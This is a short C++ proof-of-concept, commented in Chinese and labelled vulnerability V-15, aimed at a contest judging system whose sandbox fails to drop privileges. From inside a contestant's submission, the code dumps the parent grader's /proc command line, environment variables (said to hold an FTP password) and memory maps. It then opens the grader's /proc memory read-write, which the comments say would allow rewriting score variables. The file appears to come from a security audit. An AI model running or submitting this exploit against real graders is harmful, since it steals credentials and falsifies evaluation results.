// 漏洞编号: V-15  (同 uid + 无 hidepid, 选手可窥探/改写评测器)
// 原理: 降权失败使选手与评测器同 uid, /proc 未挂 hidepid,
//       因此 /proc/<ppid>/{environ,cmdline,maps,mem,fd} 全部可访问。
// 效果: 读取评测器环境变量(含 FTP 口令)、命令行、打开的文件描述符,
//       甚至通过 /proc/<ppid>/mem 直接改写评测器内存中的分数变量。
#include <cstdio>
#include <cstring>
#include <unistd.h>
#include <sys/ptrace.h>
#include <fcntl.h>

static void dump(const char *path) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) { std::fprintf(stderr, "[poc] open %s failed\n", path); return; }
    char buf[8192];
    ssize_t n = read(fd, buf, sizeof(buf) - 1);
    if (n > 0) {
        buf[n] = 0;
        std::fprintf(stderr, "[poc] --- %s ---\n%s\n", path, buf);
    }
    close(fd);
}

int main() {
    char p[256];
    pid_t ppid = getppid();
    std::fprintf(stderr, "[poc] arbiter pid = %d\n", ppid);

    std::snprintf(p, sizeof(p), "/proc/%d/cmdline", ppid); dump(p);
    std::snprintf(p, sizeof(p), "/proc/%d/environ", ppid); dump(p);
    std::snprintf(p, sizeof(p), "/proc/%d/maps",    ppid); dump(p);

    // 直接读写父进程内存(需同 uid 且允许 ptrace; 同一用户下通常可行)
    std::snprintf(p, sizeof(p), "/proc/%d/mem", ppid);
    int fd = open(p, O_RDWR);
    std::fprintf(stderr, "[poc] /proc/%d/mem open(O_RDWR) => %d %s\n",
                 ppid, fd, fd >= 0 ? "(可读写, 可改分数变量)" : "(失败)");
    if (fd >= 0) close(fd);
    return 0;
}
